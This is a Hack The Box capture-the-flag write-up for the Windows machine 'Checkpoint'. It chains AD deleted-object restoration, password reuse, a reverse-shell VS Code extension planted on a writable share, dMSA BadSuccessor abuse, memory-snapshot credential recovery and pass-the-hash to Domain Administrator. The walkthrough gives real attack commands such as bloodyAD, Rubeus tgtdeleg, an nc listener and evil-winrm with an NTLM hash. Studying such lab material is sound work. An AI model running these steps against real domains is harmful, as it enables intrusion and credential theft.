# Hack The Box - Checkpoint

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green)
![Windows](https://img.shields.io/badge/OS-Windows-blue)
![Medium](https://img.shields.io/badge/Difficulty-Medium-orange)
![Completed](https://img.shields.io/badge/Status-User%20%2B%20Root-success)

## 1. Machine Overview

| Field | Details |
|---|---|
| Machine | Checkpoint |
| Platform | Hack The Box |
| Operating System | Windows |
| Difficulty | Medium |
| Domain | checkpoint.htb |
| Domain Controller | DC01 |
| Initial Account | alex.turner |
| Initial Access | Deleted AD Object + VS Code Extension |
| User Access | ryan.brooks |
| Privilege Escalation | dMSA BadSuccessor |
| Final Access | Administrator |

## 2. Attack Path

The machine can be compromised through the following sequence:

1. Perform initial Nmap reconnaissance.
2. Enumerate Active Directory and SMB services.
3. Identify writable permissions over the Deleted Objects container.
4. Restore the deleted account `mark.davies`.
5. Reuse the provided domain password to authenticate as Mark.
6. Discover write access to the `DevDrop` SMB share.
7. Create and upload a malicious VS Code extension.
8. Obtain a reverse shell as `ryan.brooks`.
9. Enumerate Active Directory permissions using BloodHound and BloodyAD.
10. Abuse dMSA permissions through the BadSuccessor technique.
11. Obtain the `svc_deploy` credentials.
12. Access the `VMBackups` share.
13. Analyze the VMware memory snapshot.
14. Recover the local Administrator NTLM hash.
15. Reuse the hash to authenticate as Domain Administrator.

## 3. Initial Reconnaissance

The first step is to scan the target and identify open ports and running services.

```bash
nmap -sC -sV -p- -oN nmap_initial.txt TARGET_IP
```

The scan identifies important Active Directory services, including DNS, Kerberos, LDAP, SMB, and WinRM.

**Nmap Initial Scan**

![Nmap Initial Scan](Screenshots/01-nmap-recon.png)

## 4. Active Directory and SMB Enumeration

The machine follows an assumed-breach approach, starting with the provided low-privileged domain account.

First, enumerate SMB shares:

```bash
nxc smb TARGET_IP -u alex.turner -p 'PASSWORD' --shares
```

Next, enumerate writable Active Directory objects:

```bash
bloodyAD -u alex.turner -p 'PASSWORD' \
-d checkpoint.htb --host dc01.checkpoint.htb get writable
```

The enumeration reveals permissions over the Deleted Objects container and a deleted account named `mark.davies`.

**SMB and Active Directory Enumeration**

![SMB and AD Enumeration](Screenshots/02-ad-enumeration.png)

## 5. Restoring the Deleted Account

Active Directory maintains deleted objects in the Deleted Objects container for a limited period.

The initial account has sufficient permissions to restore the deleted `mark.davies` object.

Use BloodyAD to restore the object:

```bash
bloodyAD -u alex.turner -p 'PASSWORD' \
-d checkpoint.htb --host dc01.checkpoint.htb \
set restore 'DELETED_OBJECT_DN'
```

After restoration, verify that the account is available again.

**Deleted Account Restoration**

![Deleted Object Restoration](Screenshots/03-restore-mark.png)

## 6. Accessing the Mark Davies Account

The next step is to test the provided domain password against the restored account.

```bash
nxc smb TARGET_IP -u mark.davies -p 'PASSWORD'
```

The account successfully authenticates because the password is reused.

Enumerate its accessible SMB shares:

```bash
nxc smb TARGET_IP -u mark.davies -p 'PASSWORD' --shares
```

The `DevDrop` share is discovered with read and write permissions.

**Mark Davies Authentication**

![Mark Davies Authentication](Screenshots/04-mark-authentication.png)

## 7. Enumerating the DevDrop Share

The `DevDrop` share is used to store approved VS Code extensions.

Connect to the share:

```bash
smbclient //TARGET_IP/DevDrop -U 'mark.davies'
```

The share contains VSIX extension packages compatible with the installed VS Code environment.

Because Mark has write access, the share becomes an interesting target for a software supply-chain attack.

**DevDrop Share**

![DevDrop Share](Screenshots/05-devdrop-share.png)

## 8. Creating a Malicious VS Code Extension

VS Code extensions can execute code when activated.

The next step is to create a custom extension containing a reverse-shell payload.

The extension must match the expected VS Code engine version and use an activation event that causes it to execute when VS Code starts.

The extension is packaged as a `.vsix` file.

```bash
vsce package
```

The resulting package is uploaded to the writable `DevDrop` share.

**Malicious VSIX Extension**

![VSIX Extension](Screenshots/06-vsix-extension.png)

## 9. Obtaining a Shell as Ryan Brooks

The automated extension deployment process eventually installs and activates the uploaded extension.

Once activated, the extension executes its payload and connects back to the attacker's listener.

Prepare a listener:

```bash
nc -lvnp 4444
```

The resulting shell provides access as:

```text
checkpoint\ryan.brooks
```

Verify the current account:

```powershell
whoami
```

**Initial Shell as Ryan Brooks**

![Ryan Brooks Shell](Screenshots/07-ryan-shell.png)

## 10. Active Directory Permission Enumeration

After obtaining access as Ryan, enumerate the account's Active Directory permissions.

Collect BloodHound data:

```bash
rusthound-ce -d checkpoint.htb -u ryan.brooks -p 'PASSWORD' -c All
```

Analyze the resulting relationships and permissions.

The important findings are:

- `CreateChild` permission over the `DMSAHolder` organizational unit.
- `GenericWrite` permission over the `svc_deploy` service account.

These permissions create the conditions required for the next attack.

**BloodHound Permission Analysis**

![BloodHound Analysis](Screenshots/08-bloodhound-analysis.png)

## 11. Kerberos Ticket Preparation

The next stage requires Kerberos authentication material from the Ryan Brooks account.

Use Rubeus to request a delegated TGT:

```powershell
Rubeus.exe tgtdeleg /nowrap
```

Save the returned Kerberos ticket and convert it into a ccache file using Impacket:

```bash
impacket-ticketConverter ryan.kirbi ryan.ccache
```

Configure the Kerberos cache:

```bash
export KRB5CCNAME=ryan.ccache
```

This prepares the authentication context required for the dMSA attack.

**Kerberos Ticket Preparation**

![Kerberos Ticket](Screenshots/09-kerberos-ticket.png)

## 12. Exploiting dMSA — BadSuccessor

A Delegated Managed Service Account (dMSA) is an Active Directory service account designed to support managed service-account migration.

The BadSuccessor technique abuses the dMSA migration relationship and inappropriate Active Directory permissions.

Ryan's permissions allow the attack path to target the `svc_deploy` account.

The attack creates a malicious dMSA and configures the required successor relationship.

The resulting Kerberos authentication material exposes the credentials associated with `svc_deploy`.

**BadSuccessor Exploitation**

![BadSuccessor](Screenshots/10-badsuccessor.png)

## 13. Accessing the svc_deploy Account

After obtaining the service account's authentication material, use it to authenticate to the target.

Verify access to the SMB shares:

```bash
nxc smb dc01.checkpoint.htb -u svc_deploy -H 'NTLM_HASH' --shares
```

The `VMBackups` share becomes accessible.

This share contains VMware backup files that will be investigated in the next stage.

**svc_deploy Authentication**

![svc_deploy Authentication](Screenshots/11-svc-deploy.png)

## 14. VMware Backup Enumeration

Enumerate the contents of the `VMBackups` share.

```bash
smbclient //dc01.checkpoint.htb/VMBackups -U svc_deploy
```

The share contains VMware backup data, including virtual-machine disk and memory files.

The memory snapshot is particularly interesting because it may contain sensitive authentication information from the running virtual machine.

**VMBackups Share**

![VMBackups Enumeration](Screenshots/12-vmbackups.png)

## 15. Memory Forensics — Recovering Administrator Credentials

Instead of relying only on the large virtual-machine disk files, investigate the available memory snapshot.

The memory image can contain authentication artifacts and credential material.

Use an appropriate memory-forensics approach to extract the relevant Windows authentication data.

The investigation ultimately reveals the local Administrator NTLM hash.

**VMware Memory Analysis**

![Memory Forensics](Screenshots/13-memory-forensics.png)

## 16. Administrator Access

The recovered NTLM hash can be tested against the domain Administrator account.

Use Evil-WinRM with Pass-the-Hash authentication:

```bash
evil-winrm -i TARGET_IP -u Administrator -H 'NTLM_HASH'
```

After successful authentication, verify the current identity:

```powershell
whoami
whoami /groups
```

The resulting session provides Administrator-level access.

**Administrator Access**

![Administrator Access](Screenshots/14-administrator-access.png)

## 17. Retrieving the Flags

Navigate to the user desktop:

```powershell
cd C:\Users\ryan.brooks\Desktop
dir
type user.txt
```

Then retrieve the root flag:

```powershell
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

**Final Verification**

![Final Verification](Screenshots/15-final-verification.png)

## 18. Lessons Learned

This machine demonstrates several important penetration testing concepts:

- Active Directory Deleted Objects and object restoration.
- Identifying excessive Active Directory permissions.
- Password reuse between domain accounts.
- SMB share enumeration and write permissions.
- VS Code extension supply-chain attacks.
- BloodHound relationship and ACL analysis.
- Kerberos ticket extraction and conversion.
- dMSA abuse through BadSuccessor.
- VMware memory forensics.
- NTLM hash recovery and Pass-the-Hash authentication.

## Conclusion

Checkpoint demonstrates how multiple Active Directory weaknesses can be chained together to compromise an entire Windows domain.

The attack begins with a low-privileged domain account and progresses through deleted-object restoration, a malicious VS Code extension, dMSA abuse, and VMware memory forensics.

The final result is Domain Administrator access.

**Machine Status: User + Root**
